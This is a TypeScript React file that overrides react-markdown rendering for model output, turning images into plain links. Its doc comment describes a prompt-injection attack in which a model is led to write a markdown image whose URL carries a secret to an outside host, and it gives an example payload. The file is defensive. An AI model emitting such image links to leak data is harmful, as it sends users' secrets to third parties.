import type { Components } from 'react-markdown'

/**
 * Element overrides for every Markdown block that renders model output.
 *
 * Images become links. A model can be talked into writing `![](https://host/?q=<secret>)`, and an
 * `<img>` would send that request the moment it renders. The hub's CSP blocks it too, but apps
 * that reuse these components may not have that CSP. Attached images do not pass through here:
 * MessageBubble lifts `data:` images out of the text first.
 */
export const markdownComponents: Components = {
  a: ({ node: _node, children, ...props }) => (
    <a {...props} target="_blank" rel="noopener noreferrer">
      {children}
    </a>
  ),
  img: ({ src, alt }) =>
    typeof src === 'string' && src ? (
      <a href={src} target="_blank" rel="noopener noreferrer">
        {alt || src}
      </a>
    ) : (
      <>{alt}</>
    ),
}
